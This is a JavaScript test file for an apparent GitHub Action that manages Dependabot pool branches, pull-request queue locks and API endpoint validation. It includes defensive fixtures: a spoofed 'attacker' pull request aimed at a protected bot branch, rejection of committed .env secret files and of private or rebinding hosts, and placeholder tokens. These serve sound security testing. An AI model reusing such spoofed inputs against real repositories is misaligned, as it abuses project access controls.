        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/lodash-4.17.21", sha: "2".repeat(40), repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(gqlCalls.length, 0);

  // Major bot PR is converted to Draft
  await runPrValidateMode(
    mockGh,
    {
      action: "opened",
      pull_request: {
        number: 32,
        node_id: "PR_32",
        title: "chore(deps): bump react from 18.3.1 to 19.0.0",
        body: "",
        state: "open",
        draft: false,
        base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/react-19.0.0", sha: "3".repeat(40), repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(gqlCalls.some((q) => q.includes("convertPullRequestToDraft")), true);
});

test("runIssueMode reuses chore/dependabot without creating chore/dependabot-<issueNumber> even without body marker or with open PR", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runIssueMode } = await import("../action/handlers.mjs");
  const createdRefs = [];
  const gqlMutations = [];
  const botComments = [];
  const mockGh = {
    owner: "eggysh",
    repo: "demo",
    repository: "eggysh/demo",
    repoWebUrl: "https://github.com/eggysh/demo",
    async rest(path, init = {}) {
      if (path === "/repos/eggysh/demo/git/ref/heads/dev") {
        return { ok: true, status: 200, data: { object: { sha: "d".repeat(40) } } };
      }
      if (path === "/repos/eggysh/demo/git/ref/heads/chore/dependabot") {
        return { ok: true, status: 200, data: { object: { sha: "d".repeat(40) } } };
      }
      if (path.startsWith("/repos/eggysh/demo/pulls?state=open&head=")) {
        return {
          ok: true,
          status: 200,
          data: [{ number: 99, title: "chore: dependabot", head: { repo: { full_name: "eggysh/demo" } } }],
        };
      }
      if (init.method === "POST" && path === "/repos/eggysh/demo/git/refs") {
        if (init.body?.ref) createdRefs.push(init.body.ref);
        return { ok: true, status: 201, data: {} };
      }
      if (path.includes("/issues/15/comments")) {
        return { ok: true, status: 200, data: [] };
      }
      return { ok: true, status: 200, data: {} };
    },
    async graphql(query, variables = {}) {
      if (query.includes("linkedBranches")) {
        return { ok: true, status: 200, data: { node: { linkedBranches: { nodes: [] } } } };
      }
      gqlMutations.push({ query, variables });
      return { ok: true, status: 200, data: {} };
    },
    async findCommentWithMarker() {
      return null;
    },
    async upsertBotComment(_issueNumber, _marker, body) {
      botComments.push(body);
      return { id: 1 };
    },
  };

  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      dependabotMode: "branch-pool",
      dependabotPoolBranch: "chore/dependabot",
      workflowMode: "action",
    })
  );

  await runIssueMode(
    mockGh,
    {
      action: "opened",
      issue: {
        number: 15,
        node_id: "I_pool_15",
        title: "chore: dependabot",
        body: "Automated Dependabot pool tracking issue (no existing-branch marker).",
        author_association: "OWNER",
        user: { login: "mnrendra" },
      },
      repository: { node_id: "R_demo" },
    },
    poolCfg
  );

  assert.deepEqual(createdRefs, []);
  assert.deepEqual(gqlMutations, []);
  assert.equal(botComments.some((b) => b.includes("chore/dependabot-15")), false);
  assert.equal(botComments.some((b) => b.includes("chore/dependabot")), true);
});

test("pre-commit hook keeps .env.test subject to sensitive-file rejection", () => {
  const hook = readFileSync(join(ROOT_DIR, ".githooks", "pre-commit"), "utf8");
  const exemptLine = hook.split(/\r?\n/).find((l) => l.startsWith("sensitive_files="));
  assert.ok(exemptLine);
  assert.match(exemptLine, /\\\.\(example\|sample\|template\)\$/);
  assert.doesNotMatch(exemptLine, /\|test\)\$/);
});

test("verify-security enforces 64 MiB tracked scan, rejects .env-prod/.env.test/.deepsec, allows .env-staging.example, and verifies Node 24 pins + LCOV CI", () => {
  assert.equal(readFileSync(join(ROOT_DIR, ".nvmrc"), "utf8").trim(), "24");
  assert.equal(readFileSync(join(ROOT_DIR, ".node-version"), "utf8").trim(), "24");
  const ciYml = readFileSync(join(ROOT_DIR, ".github", "workflows", "ci.yml"), "utf8");
  assert.match(ciYml, /pnpm test:coverage/);
  assert.match(ciYml, /files:\s*coverage\/lcov\.info/);

  const verifierSrc = readFileSync(join(ROOT_DIR, "scripts", "verify-security.mjs"), "utf8");
  assert.match(verifierSrc, /maxBuffer:\s*64\s*\*\s*1024\s*\*\s*1024/);

  const tmpRepo = mkdtempSync(join(tmpdir(), "eggy-gitops-sec-"));
  try {
    mkdirSync(join(tmpRepo, "scripts"), { recursive: true });
    writeFileSync(join(tmpRepo, "scripts", "verify-security.mjs"), verifierSrc, "utf8");
    writeFileSync(join(tmpRepo, "package.json"), JSON.stringify({ name: "sec-fixture", private: true }), "utf8");
    writeFileSync(join(tmpRepo, ".env-staging.example"), "API_URL=https://api.eggy.example\n", "utf8");
    writeFileSync(join(tmpRepo, ".env_production.sample"), "API_URL=https://api.eggy.example\n", "utf8");
    writeFileSync(join(tmpRepo, "docker.env.template"), "PORT=3000\n", "utf8");
    execFileSync("git", ["init", "-q"], { cwd: tmpRepo });
    execFileSync("git", ["add", "."], { cwd: tmpRepo });

    const cleanRes = spawnSync(process.execPath, [join(tmpRepo, "scripts", "verify-security.mjs")], {
      cwd: tmpRepo,
      encoding: "utf8",
    });
    assert.equal(cleanRes.status, 0, cleanRes.stderr || cleanRes.stdout);

    for (const forbiddenRel of [".env-prod", ".env.test", ".deepsec/findings.json"]) {
      const targetPath = join(tmpRepo, forbiddenRel);
      mkdirSync(dirname(targetPath), { recursive: true });
      writeFileSync(targetPath, "PLACEHOLDER=1\n", "utf8");
      execFileSync("git", ["add", "-f", forbiddenRel], { cwd: tmpRepo });
      const badRes = spawnSync(process.execPath, [join(tmpRepo, "scripts", "verify-security.mjs")], {
        cwd: tmpRepo,
        encoding: "utf8",
      });
      assert.equal(badRes.status, 1, `Expected ${forbiddenRel} to fail verify-security.mjs`);
      execFileSync("git", ["rm", "-f", "-q", forbiddenRel], { cwd: tmpRepo });
    }
  } finally {
    rmSync(tmpRepo, { recursive: true, force: true });
  }
});

test("graphql converts bounded-read failures into the GraphQL failure result", async () => {
  const { createGitHubClient } = await import("../action/github.mjs");
  let mode = "truncate";
  await withMockServer(
    (req, res) => {
      if (mode === "truncate") {
        res.writeHead(200, { "Content-Type": "application/json", "Content-Length": "4096" });
        res.write('{"data":{"partial":');
        setTimeout(() => res.destroy(), 20);
        return;
      }
      res.writeHead(200, { "Content-Type": "application/json" });
      const chunk = "x".repeat(1024 * 1024);
      let sent = 0;
      const pump = () => {
        while (sent < 11) {
          sent += 1;
          if (!res.write(chunk)) {
            res.once("drain", pump);
            return;
          }
        }
        res.end();
      };
      res.on("error", () => {});
      pump();
    },
    async (origin) => {
      const gh = createGitHubClient({
        token: "ghs_explicitToken0123456789abcdef",
        repository: "mnrendra/demo",
        apiUrl: origin,
        graphqlUrl: `${origin}/graphql`,
        serverUrl: origin,
        timeoutMs: 5000,
      });
      const truncated = await gh.graphql("query { viewer { login } }");
      assert.equal(truncated.ok, false);
      assert.equal(truncated.status, 200);
      assert.equal(truncated.data, null);
      assert.equal(Array.isArray(truncated.errors) && truncated.errors.length === 1, true);

      mode = "oversize";
      const oversize = await gh.graphql("query { viewer { login } }");
      assert.equal(oversize.ok, false);
      assert.match(oversize.errors[0].message, /exceeded \d+ bytes limit/);
    }
  );
});

test("dependabot pool branch is validated against the resolved release namespace", async () => {
  const { buildBranchMatrix, resolveRepoEggyConfig, validateDependabotPoolBranch } = await import(
    "../action/gitops.mjs"
  );
  const reserved = { mainBranch: "main", devBranch: "dev", hotfixBranch: "hotfix" };

  assert.equal(validateDependabotPoolBranch("chore/dependabot", reserved), "chore/dependabot");
  assert.equal(
    validateDependabotPoolBranch("chore/dependabot", { ...reserved, releaseStem: "chore/releases" }),
    "chore/dependabot"
  );
  assert.throws(() => validateDependabotPoolBranch("release/v1.2.3", reserved), /protected branches/);
  assert.throws(
    () => validateDependabotPoolBranch("chore/releases/v1.2.3", { ...reserved, releaseStem: "chore/releases" }),
    /protected branches/
  );
  assert.throws(
    () => validateDependabotPoolBranch("chore/releases", { ...reserved, releaseStem: "chore/releases" }),
    /protected branches/
  );
  assert.throws(
    () => validateDependabotPoolBranch("chore/pool", { ...reserved, releaseStem: "chore/pool/rel" }),
    /protected branches/
  );
  assert.throws(() => validateDependabotPoolBranch("fix/hotfix", { ...reserved, hotfixBranch: "fix/hotfix/x" }), /protected branches/);

  assert.throws(
    () =>
      resolveRepoEggyConfig(
        JSON.stringify({
          mainBranch: "main",
          devBranch: "dev",
          releaseBranch: "chore/releases/v*",
          dependabotMode: "branch-pool",
          dependabotPoolBranch: "chore/releases/v1.2.3",
        })
      ),
    /cannot conflict with protected branches/
  );
  const matrix = buildBranchMatrix({
    releaseBranch: "chore/releases/v*",
    dependabotPoolBranch: "chore/dependabot",
  });
  assert.equal(matrix.dependabotPoolBranch, "chore/dependabot");
  assert.equal(matrix.releaseBranch, "chore/releases");
});

function makeQueueMockGh({ openPrs, queuedPrNumbers = [], queuedBehind = {}, fullPrs = {}, issues = {}, commits = {} }) {
  const calls = [];
  const comments = [];
  return {
    calls,
    comments,
    repository: "mnrendra/demo",
    async rest(path, init) {
      const method = init?.method || "GET";
      calls.push({ method, path, body: init?.body });
      if (method === "POST" && path.endsWith("/check-runs")) {
        return { status: 201, ok: true, data: {} };
      }
      if (method !== "GET") return { status: 200, ok: true, data: {} };
      if (path.includes("/pulls?state=open&base=dev")) {
        return { status: 200, ok: true, data: openPrs };
      }
      if (path.startsWith("/repos/mnrendra/demo/pulls?state=open&per_page=100")) {
        return { status: 200, ok: true, data: openPrs };
      }
      const pullMatch = path.match(/^\/repos\/mnrendra\/demo\/pulls\/(\d+)$/);
      if (pullMatch && fullPrs[pullMatch[1]]) {
        return { status: 200, ok: true, data: fullPrs[pullMatch[1]] };
      }
      const commitsMatch = path.match(/^\/repos\/mnrendra\/demo\/pulls\/(\d+)\/commits\?per_page=100&page=1$/);
      if (commitsMatch && commits[commitsMatch[1]]) {
        return { status: 200, ok: true, data: commits[commitsMatch[1]] };
      }
      const issueMatch = path.match(/^\/repos\/mnrendra\/demo\/issues\/(\d+)$/);
      if (issueMatch && issues[issueMatch[1]]) {
        return { status: 200, ok: true, data: issues[issueMatch[1]] };
      }
      if (path.includes("/comments")) {
        return { status: 200, ok: true, data: [] };
      }
      return { status: 404, ok: false, data: null };
    },
    async graphql() {
      return { status: 200, ok: true, data: {} };
    },
    async findCommentWithMarker(prNumber) {
      if (queuedBehind[prNumber]) {
        return {
          id: prNumber,
          body: [
            "<!-- eggy-pr-guard -->",
            "🔒 **Pull Request Queued — Target Branch `dev` Is Currently Locked**",
            "",
            `- Target branch 'dev' is currently locked while Pull Request #${queuedBehind[prNumber]} ("feat: owner") is still being processed.`,
          ].join("\n"),
        };
      }
      // Legacy/unparseable queue notice without a blocker PR number.
      if (queuedPrNumbers.includes(prNumber)) {
        return { id: prNumber, body: "<!-- eggy-pr-guard -->\n🔒 **Pull Request Queued — Target Branch `dev` Is Currently Locked**" };
      }
      return null;
    },
    async upsertBotComment(prNumber, _marker, body) {
      comments.push({ prNumber, body });
    },
  };
}

function makeHumanPr(number, slug, overrides = {}) {
  return {
    number,
    title: `feat: ${slug}`,
    body: `Closes #${number}`,
    state: "open",
    draft: false,
    base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
    head: { ref: `feat/${slug}`, sha: String(number % 10).repeat(40), repo: { full_name: "mnrendra/demo" } },
    user: { login: "mnrendra", type: "User" },
    ...overrides,
  };
}

test("devQueueLock preserves active queue ownership when an older PR reopens", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");
  const cfg = resolveRepoEggyConfig(JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "all" }));

  const pr5 = makeHumanPr(5, "older");
  const pr10 = makeHumanPr(10, "active");
  const shared = {
    issues: {
      5: { number: 5, title: "feat: older", state: "open", author_association: "OWNER" },
      10: { number: 10, title: "feat: active", state: "open", author_association: "OWNER" },
    },
    commits: {
      5: [{ sha: pr5.head.sha, commit: { message: "feat: older" }, parents: [{}] }],
      10: [{ sha: pr10.head.sha, commit: { message: "feat: active" }, parents: [{}] }],
    },
    fullPrs: { 5: pr5, 10: pr10 },
  };

  // Reopening #5 while #10 holds the queue must queue #5 behind #10.
  const reopenGh = makeQueueMockGh({ openPrs: [pr5, pr10], ...shared });
  await assert.rejects(
    runPrValidateMode(reopenGh, { action: "reopened", pull_request: pr5 }, cfg),
    /locked while Pull Request #10/
  );

  // The active owner #10 keeps passing while #5 sits queued behind it (no mutual deadlock).
  const ownerGh = makeQueueMockGh({ openPrs: [pr5, pr10], queuedBehind: { 5: 10 }, ...shared });
  await runPrValidateMode(ownerGh, { action: "synchronize", pull_request: pr10 }, cfg);

  // Strict FIFO still applies to a non-queued older PR.
  const fifoGh = makeQueueMockGh({ openPrs: [pr5, pr10], ...shared });
  await assert.rejects(
    runPrValidateMode(fifoGh, { action: "synchronize", pull_request: pr10 }, cfg),
    /locked while Pull Request #5/
  );

  // A reopened owner proceeds while the only other PR is still queued behind it.
  const soloGh = makeQueueMockGh({ openPrs: [pr5, pr10], queuedBehind: { 10: 5 }, ...shared });
  await runPrValidateMode(soloGh, { action: "reopened", pull_request: pr5 }, cfg);
});

test("devQueueLock keeps a stale queued FIFO head blocking until the close handler unlocks it", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");
  const cfg = resolveRepoEggyConfig(JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "all" }));

  const pr10 = makeHumanPr(10, "queued-head");
  const pr11 = makeHumanPr(11, "queued-middle");
  const pr12 = makeHumanPr(12, "queued-tail");
  const shared = {
    issues: { 12: { number: 12, title: "feat: queued-tail", state: "open", author_association: "OWNER" } },
    commits: { 12: [{ sha: pr12.head.sha, commit: { message: "feat: queued-tail" }, parents: [{}] }] },
    fullPrs: { 10: pr10, 11: pr11, 12: pr12 },
  };

  // Owner #5 closed but its close handler has not run yet: #10 still shows a stale queue notice.
  // A synchronize on #12 must not skip the pending FIFO head #10.
  const staleGh = makeQueueMockGh({ openPrs: [pr10, pr12], queuedBehind: { 10: 5 }, ...shared });
  await assert.rejects(
    runPrValidateMode(staleGh, { action: "synchronize", pull_request: pr12 }, cfg),
    /locked while Pull Request #10/
  );

  // A queued PR is skipped only while the PR named in its notice is still open; the live owner blocks.
  const liveGh = makeQueueMockGh({ openPrs: [pr10, pr11, pr12], queuedBehind: { 10: 11 }, ...shared });
  await assert.rejects(
    runPrValidateMode(liveGh, { action: "synchronize", pull_request: pr12 }, cfg),
    /locked while Pull Request #11/
  );

  // A queue notice without a parseable blocker number fails closed (the PR stays the FIFO head).
  const legacyGh = makeQueueMockGh({ openPrs: [pr10, pr12], queuedPrNumbers: [10], ...shared });
  await assert.rejects(
    runPrValidateMode(legacyGh, { action: "synchronize", pull_request: pr12 }, cfg),
    /locked while Pull Request #10/
  );

  // Once the head is unblocked (no queue notice), #12 still queues behind it.
  const headGh = makeQueueMockGh({ openPrs: [pr10, pr12], ...shared });
  await assert.rejects(
    runPrValidateMode(headGh, { action: "synchronize", pull_request: pr12 }, cfg),
    /locked while Pull Request #10/
  );

  // With no open predecessor, #12 passes.
  const soloGh = makeQueueMockGh({ openPrs: [pr12], ...shared });
  await runPrValidateMode(soloGh, { action: "synchronize", pull_request: pr12 }, cfg);
});

function getValidateCheckRuns(gh) {
  return gh.calls
    .filter((c) => c.method === "POST" && c.path === "/repos/mnrendra/demo/check-runs")
    .map((c) => c.body)
    .filter((body) => body?.name === "validate");
}

test("queue unlock revalidates the FIFO head (ready bot #11 before human #12)", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrCloseMode } = await import("../action/handlers.mjs");

  const pr11 = {
    number: 11,
    title: "chore(deps): bump lodash from 4.17.20 to 4.17.21",
    state: "open",
    draft: false,
    base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
    head: { ref: "dependabot/npm_and_yarn/lodash-4.17.21", sha: "b".repeat(40), repo: { full_name: "mnrendra/demo" } },
    user: { login: "dependabot[bot]", type: "Bot" },
  };
  const pr12 = makeHumanPr(12, "human");
  const pr13Draft = makeHumanPr(13, "draft", { draft: true });
  const closedEvent = {
    action: "closed",
    pull_request: { ...makeHumanPr(10, "active"), merged: false },
  };

  const allCfg = resolveRepoEggyConfig(JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "all" }));
  const gh = makeQueueMockGh({ openPrs: [pr13Draft, pr12, pr11], fullPrs: { 11: pr11, 12: pr12, 13: pr13Draft } });
  await runPrCloseMode(gh, closedEvent, allCfg);
  const fetched = gh.calls.filter((c) => /^\/repos\/mnrendra\/demo\/pulls\/\d+$/.test(c.path)).map((c) => c.path);
  assert.equal(fetched[0], "/repos/mnrendra/demo/pulls/11");
  assert.equal(fetched.includes("/repos/mnrendra/demo/pulls/12"), false);

  // Priority sync PRs still go first.
  const syncPr = makeHumanPr(20, "sync", { title: "chore: sync main", head: { ref: "main", sha: "c".repeat(40), repo: { full_name: "mnrendra/demo" } } });
  const syncGh = makeQueueMockGh({
    openPrs: [pr11, syncPr],
    fullPrs: { 11: pr11, 20: syncPr },
    issues: { 20: { number: 20, title: "chore: sync main", state: "open", author_association: "OWNER" } },
    commits: { 20: [{ sha: syncPr.head.sha, commit: { message: "chore: sync main" }, parents: [{}] }] },
  });
  await runPrCloseMode(syncGh, closedEvent, allCfg);
  assert.equal(
    syncGh.calls.find((c) => /^\/repos\/mnrendra\/demo\/pulls\/\d+$/.test(c.path))?.path,
    "/repos/mnrendra/demo/pulls/20"
  );
  const syncChecks = getValidateCheckRuns(syncGh);
  assert.deepEqual(
    syncChecks.map((b) => [b.head_sha, b.conclusion]),
    [[syncPr.head.sha, "success"]]
  );

  // In ready-only mode Draft PRs never block, so the Ready FIFO head is unlocked first.
  const readyOnlyCfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "ready-only" })
  );
  const draftFirst = makeHumanPr(3, "early-draft", { draft: true });
  const roGh = makeQueueMockGh({
    openPrs: [draftFirst, pr12],
    fullPrs: { 3: draftFirst, 12: pr12 },
    issues: { 12: { number: 12, title: "feat: human", state: "open", author_association: "OWNER" } },
    commits: { 12: [{ sha: pr12.head.sha, commit: { message: "feat: human" }, parents: [{}] }] },
  });
  await runPrCloseMode(roGh, closedEvent, readyOnlyCfg);
  assert.equal(
    roGh.calls.find((c) => /^\/repos\/mnrendra\/demo\/pulls\/\d+$/.test(c.path))?.path,
    "/repos/mnrendra/demo/pulls/12"
  );
  const roChecks = getValidateCheckRuns(roGh);
  assert.deepEqual(
    roChecks.map((b) => [b.head_sha, b.conclusion]),
    [[pr12.head.sha, "success"]]
  );
});

test("custom matrix inputs preserve the configured dependabot pool target rule", async () => {
  const tmp = mkdtempSync(join(tmpdir(), "eggy-gitops-pool-"));
  const eggyJson = JSON.stringify({ mainBranch: "main", devBranch: "dev", dependabotMode: "branch-pool" });
  try {
    await withMockServer(
      (req, res) => {
        const url = req.url || "/";
        res.setHeader("Content-Type", "application/json");
        if (url === "/repos/mnrendra/demo/contents/.github/eggy.json") {
          res.writeHead(200);
          res.end(
            JSON.stringify({
              type: "file",
              size: eggyJson.length,
              encoding: "base64",
              content: Buffer.from(eggyJson, "utf8").toString("base64"),
            })
          );
          return;
        }
        if (url.includes("/pulls?") || url.includes("/comments") || url.includes("/issues?")) {
          res.writeHead(200);
          res.end(JSON.stringify([]));
          return;
        }
        res.writeHead(404);
        res.end(JSON.stringify({ message: "Not Found" }));
      },
      async (origin) => {
        const evPath = join(tmp, "ev-pr.json");
        writeFileSync(
          evPath,
          JSON.stringify({
            action: "opened",
            pull_request: {
              number: 31,
              title: "feat: sneak",
              body: "",
              state: "open",
              draft: false,
              base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
              head: { ref: "feat/sneak", sha: "1".repeat(40), repo: { full_name: "mnrendra/demo" } },
              user: { login: "attacker", type: "User" },
            },
          })
        );
        const run = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
          "INPUT_DEV-ALLOWED-BOTS": "dependabot[bot]:dependabot/",
          GITHUB_EVENT_NAME: "pull_request_target",
          GITHUB_EVENT_PATH: evPath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: origin,
          GITHUB_GRAPHQL_URL: `${origin}/graphql`,
          GITHUB_SERVER_URL: origin,
        });
        const output = `${run.stdout}\n${run.stderr}`;
        assert.notEqual(run.status, 0);
        assert.doesNotMatch(output, /may only target/);
        assert.match(output, /'chore\/dependabot' only accepts Pull Requests from/);
      }
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("GitHub API client strips UTF-8 BOM from bounded REST and GraphQL responses", async () => {
  const { createGitHubClient } = await import("../action/github.mjs");
  await withMockServer(
    (req, res) => {
      const url = req.url || "/";
      res.writeHead(200, { "Content-Type": "application/json; charset=utf-8" });
      if (url === "/graphql") {
        res.end(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(JSON.stringify({ data: { ok: true } }))]));
        return;
      }
      res.end(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(JSON.stringify({ ok: true, id: 7 }))]));
    },
    async (origin) => {
      const gh = createGitHubClient({
        token: "ghs_explicitToken0123456789abcdef",
        repository: "mnrendra/demo",
        apiUrl: origin,
        graphqlUrl: `${origin}/graphql`,
        serverUrl: origin,
        timeoutMs: 5000,
      });
      const restRes = await gh.rest("/repos/mnrendra/demo/tags");
      assert.equal(restRes.ok, true);
      assert.deepEqual(restRes.data, { ok: true, id: 7 });
      const gqlRes = await gh.graphql("query { ok }", {});
      assert.equal(gqlRes.ok, true);
      assert.deepEqual(gqlRes.data, { ok: true });
    }
  );
});

test("resolveRepoEggyConfig parses and validates dependabotPromote", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");

  const repoEggyRaw = readFileSync(join(ROOT_DIR, ".github", "eggy.json"), "utf8");
  const repoCfg = resolveRepoEggyConfig(repoEggyRaw);
  assert.deepEqual(repoCfg.dependabotPromote, {
    mode: "rolling-pr",
    schedule: "weekly",
    day: "wednesday",
  });

  const normalized = resolveRepoEggyConfig(
    JSON.stringify({
      dependabotPromote: { mode: "MANUAL", schedule: "Daily", day: "Friday" },
    })
  );
  assert.deepEqual(normalized.dependabotPromote, {
    mode: "manual",
    schedule: "daily",
    day: "friday",
  });

  const autoMergeBiweekly = resolveRepoEggyConfig(
    JSON.stringify({
      dependabotPromote: { mode: "auto-merge", schedule: "biweekly", day: "wednesday" },
    })
  );
  assert.deepEqual(autoMergeBiweekly.dependabotPromote, {
    mode: "auto-merge",
    schedule: "biweekly",
    day: "wednesday",
  });

  const emptyPromote = resolveRepoEggyConfig(JSON.stringify({ dependabotPromote: {} }));
  assert.equal("dependabotPromote" in emptyPromote, false);

  assert.throws(
    () => resolveRepoEggyConfig(JSON.stringify({ dependabotPromote: "weekly" })),
    /dependabotPromote.*must be an object/
  );
  assert.throws(
    () => resolveRepoEggyConfig(JSON.stringify({ dependabotPromote: { mode: "instant" } })),
    /dependabotPromote\.mode/
  );
  assert.throws(
    () => resolveRepoEggyConfig(JSON.stringify({ dependabotPromote: { schedule: "hourly" } })),
    /dependabotPromote\.schedule/
  );
  assert.throws(
    () => resolveRepoEggyConfig(JSON.stringify({ dependabotPromote: { day: "funday" } })),
    /dependabotPromote\.day/
  );
});

test("trusted-api-host allows exact private GHES hostname and persists to post-job revocation state", async () => {
  const { createGitHubClient, normalizeTrustedHost, validateEndpointUrl } = await import("../action/github.mjs");
  const { normalizeApiUrl } = await import("../action/oidc.mjs");

  assert.equal(normalizeTrustedHost("  GitHub.Internal. "), "github.internal");
  assert.equal(normalizeTrustedHost("[fd00::1]"), "fd00::1");
  for (const bad of ["https://github.internal", "*.internal", "github.internal:8443", "github.internal/api", "bad host"]) {
    assert.throws(() => normalizeTrustedHost(bad), /single exact hostname/, bad);
  }

  // Private .internal host is rejected by default.
  assert.throws(
    () => validateEndpointUrl("GITHUB_API_URL", "https://github.internal/api/v3"),
    /disallowed private or rebinding host/
  );
  assert.throws(
    () => normalizeApiUrl("https://github.internal/api/v3"),
    /disallowed private or rebinding host/
  );

  // Exact trusted-api-host allowlists only that HTTPS host.
  assert.equal(
    validateEndpointUrl("GITHUB_API_URL", "https://github.internal/api/v3", {
      trustedApiHost: "github.internal",
    }),
    "https://github.internal/api/v3"
  );
  assert.equal(
    normalizeApiUrl("https://github.internal/api/v3", "GITHUB_API_URL", {
      trustedApiHost: "github.internal",
    }),
    "https://github.internal/api/v3"
  );
  assert.throws(
    () =>
      validateEndpointUrl("GITHUB_API_URL", "https://other.internal/api/v3", {
        trustedApiHost: "github.internal",
      }),
    /disallowed private or rebinding host/
  );
  assert.throws(
    () =>
      validateEndpointUrl("GITHUB_API_URL", "http://github.internal/api/v3", {
        trustedApiHost: "github.internal",
      }),
    /must use HTTPS/
  );

  const client = createGitHubClient({
    token: "ghs_explicitToken0123456789abcdef",
    repository: "mnrendra/demo",
    apiUrl: "https://github.internal/api/v3",
    graphqlUrl: "https://github.internal/api/graphql",
    serverUrl: "https://github.internal",
    trustedApiHost: "github.internal",
    timeoutMs: 5000,
  });
  assert.equal(client.serverUrl, "https://github.internal");

  // End-to-end: main.mjs rejects disallowed GITHUB_API_URL before OIDC minting, and persists STATE_trusted_api_host when configured.
  const tmp = mkdtempSync(join(tmpdir(), "eggy-trusted-host-"));
  let brokerCalled = 0;
  try {
    await withMockServer(
      (req, res) => {
        const url = req.url || "/";
        res.setHeader("Content-Type", "application/json");
        if (url.startsWith("/oidc?")) {
          res.writeHead(200);
          res.end(JSON.stringify({ value: FAKE_JWT }));
          return;
        }
        if (url === "/token" && req.method === "POST") {
          brokerCalled += 1;
          res.writeHead(200);
          res.end(
            JSON.stringify({
              token: MINTED_TOKEN,
              expires_at: "2026-12-07T10:00:00Z",
              repository: "mnrendra/demo",
            })
          );
          return;
        }
        res.writeHead(404);
        res.end(JSON.stringify({}));
      },
      async (origin) => {
        const outBlocked = join(tmp, "out-blocked.txt");
        const stateBlocked = join(tmp, "state-blocked.txt");
        writeFileSync(outBlocked, "");
        writeFileSync(stateBlocked, "");

        const blockedRun = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          INPUT_MODE: "token",
          "INPUT_BROKER-URL": origin,
          ACTIONS_ID_TOKEN_REQUEST_URL: `${origin}/oidc?x=1`,
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc_req_tok",
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: "https://github.internal/api/v3",
          GITHUB_OUTPUT: outBlocked,
          GITHUB_STATE: stateBlocked,
        });
        assert.notEqual(blockedRun.status, 0);
        assert.equal(brokerCalled, 0, "must fail before minting an un-revocable token");

        const outAllowed = join(tmp, "out-allowed.txt");
        const stateAllowed = join(tmp, "state-allowed.txt");
        writeFileSync(outAllowed, "");
        writeFileSync(stateAllowed, "");

        const allowedRun = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          INPUT_MODE: "token",
          "INPUT_BROKER-URL": origin,
          "INPUT_TRUSTED-API-HOST": "github.internal",
          ACTIONS_ID_TOKEN_REQUEST_URL: `${origin}/oidc?x=2`,
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc_req_tok",
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: "https://github.internal/api/v3",
          GITHUB_OUTPUT: outAllowed,
          GITHUB_STATE: stateAllowed,
        });
        assert.equal(allowedRun.status, 0, allowedRun.stderr);
        assert.equal(brokerCalled, 1);
        const saved = parseRunnerFile(readFileSync(stateAllowed, "utf8"));
        assert.equal(saved.trusted_api_host, "github.internal");
        assert.equal(saved.token, MINTED_TOKEN);

        // post.mjs without STATE_trusted_api_host skips revocation on .internal host.
        const postSkipped = await runNodeScript(POST_ENTRY, {
          PATH: process.env.PATH,
          STATE_token: saved.token,
          STATE_timeout_ms: "2000",
          GITHUB_API_URL: "https://github.internal/api/v3",
        });
        assert.equal(postSkipped.status, 0);
        assert.match(postSkipped.stdout, /Skipping token revocation:.*disallowed private or rebinding host/);

        // post.mjs with STATE_trusted_api_host passes URL validation (only fails on unreachable DNS, not URL rejection).
        const postTrusted = await runNodeScript(POST_ENTRY, {
          PATH: process.env.PATH,
          STATE_token: saved.token,
          STATE_timeout_ms: "1500",
          STATE_trusted_api_host: saved.trusted_api_host,
          GITHUB_API_URL: "https://github.internal/api/v3",
        });
        assert.equal(postTrusted.status, 0);
        assert.doesNotMatch(postTrusted.stdout, /Skipping token revocation:/);
        assert.match(postTrusted.stdout, /Token revocation failed:/);
      }
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("validateDependabotPoolBranch checks main/dev ref namespaces and isDependabotPrSafeMinorOrPatch rejects unversioned codeql-action group", async () => {
  const { isDependabotPrSafeMinorOrPatch, validateDependabotPoolBranch } = await import(
    "../action/gitops.mjs"
  );

  // Bidirectional namespace conflict checks for mainBranch and devBranch.
  assert.throws(
    () =>
      validateDependabotPoolBranch("chore/main/dependabot", {
        mainBranch: "chore/main",
        devBranch: "dev",
        hotfixBranch: "hotfix",
      }),
    /protected branches/
  );
  assert.throws(
    () =>
      validateDependabotPoolBranch("chore/main", {
        mainBranch: "chore/main/prod",
